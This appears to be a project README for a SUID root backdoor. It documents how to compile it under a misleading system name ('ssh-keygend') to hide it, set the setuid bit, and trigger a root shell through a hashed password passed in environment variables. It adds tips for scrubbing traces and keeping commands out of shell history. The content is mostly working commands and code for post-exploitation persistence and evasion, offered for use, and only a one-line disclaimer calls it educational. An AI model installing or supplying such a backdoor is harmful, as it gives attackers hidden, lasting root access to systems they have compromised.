# sha256_suid_backdoor

## Overview

A password-protected SUID root program. The password can be supplied either as a positional argument or, preferably, via an environment variable so that it never appears in `ps` output or `/proc/<pid>/cmdline`. If the SHA-256 hash of the provided password matches the hardcoded target hash, the program elevates to root by `setgid(0)` / `setuid(0)` and executes the command via `/bin/sh`.

It can be used in post-exploitation, remember to replace the hash string calculated from a strong password.

## Build

Move this file to a folder similar to `/usr/bin` to hide it. However, check if the binary with target filename exists.

```bash
gcc -O2 -Wall -o /usr/bin/ssh-keygend backdoor.c
```

## Setup (as root)

```bash
chown root:root /usr/bin/ssh-keygend
chmod 4755 /usr/bin/ssh-keygend
```

## Usage

### Method 1: positional arguments (legacy)

The password ends up in the process command line and is visible to every user on the box via `ps` / `/proc/<pid>/cmdline`.

```bash
ssh-keygend <password> <command>
ssh-keygend 123123123 '/bin/sh -i'   # interactive root shell
```

### Method 2: environment variables (recommended)

The password is read from `BDPW`, the command from `BDCMD`. `BDCMD` takes precedence; if it is unset, the command falls back to `argv[2]` (which requires `argc == 3`).

```bash
BDPW='123123123' BDCMD='id' ssh-keygend
BDPW='123123123' ssh-keygend x 'id'   # password via env, command via argv[2]
```

**Trace scrubbing:** once the password hash has been verified, the program immediately calls `unsetenv("BDPW")` and `unsetenv("BDCMD")` before executing the command, so the variables do not leak into the child process environment.

**Notes and caveats:**

- Writing the password literally on an interactive command line stores it in your shell history (`~/.bash_history`, `~/.zsh_history`) and, depending on the shell, may briefly export it. Use the `read` pattern below instead.
- `/proc/<pid>/environ` is readable by the process owner and root while the process is alive. The window is tiny here (the variable is removed before the shell is spawned), but on a multi-user box a same-user snoop racing you with a tight polling loop is the remaining exposure.
- Use a leading space or `HISTCONTROL=ignorespace` to keep the line out of history where supported.

```bash
read -rs BDPW; export BDPW
ssh-keygend x 'id'
unset BDPW
```

### Environment variables reference

| Variable | Meaning |
| --- | --- |
| `BDPW` | Password. Takes precedence over `argv[1]`. Ignored when empty. |
| `BDCMD` | Command to run as root. Falls back to `argv[2]`. |

### Exit codes

| Code | Meaning |
| --- | --- |
| `0` | Command executed successfully |
| `1` | Bad arguments (wrong `argc`, empty or oversized password/command) |
| `2` | Password hash mismatch |
| `3` | `setgid(0)` failed — command **not** executed |
| `4` | `setuid(0)` failed — command **not** executed |
| `5` | Escalation not effective (`geteuid`/`getegid` still not 0) — command **not** executed |

### Fail-closed privilege escalation

The command is executed **only** after the full privilege transition has been verified. Each step is checked individually and any failure aborts before `execl()`:

```c
if (setgid(0) != 0) { die("setgid failed\n"); return 3; }
if (setuid(0) != 0) { die("setuid failed\n"); return 4; }
if (geteuid() != 0 || getegid() != 0) { die("privilege escalation not effective\n"); return 5; }
execl("/bin/sh", "sh", "-c", cmd, NULL);
```

Why the order and the extra check matter:

- `setgid()` runs **before** `setuid()`. After `setuid(0)` the process has dropped out of the saved-set-uid escape hatch, so it can no longer call `setgid()` at all — reversing the order silently leaves the real gid unchanged while still returning success.
- A successful `setuid()` return is not proof of success in hardened/container/`nosuid`-adjacent setups where the elevation can be a no-op. Re-reading `geteuid()`/`getegid()` is the only authoritative test.
- On failure the process exits with a distinct non-zero code and writes a message to stderr via raw `write(2)` (no stdio, no inherited file-stream state under SUID); the command string is never handed to a shell.

## Verification

```bash
# Confirm the password never reaches the kernel's argv:
sudo strace -f -e trace=execve -s 200 env BDPW='123123123' BDCMD='id' ssh-keygend 2>&1 \
  | grep 'execve("/usr/bin/ssh-keygend"'
# → execve("/usr/bin/ssh-keygend", ["ssh-keygend"], ...)   password absent

# Confirm the variables are scrubbed before the command runs:
BDPW='123123123' BDCMD='env | grep -E "^(BDPW|BDCMD)=" || echo scrubbed' ssh-keygend
# → scrubbed
```

## Disclaimer

This project is for **educational and CTF purposes only**. Do not deploy on production systems.
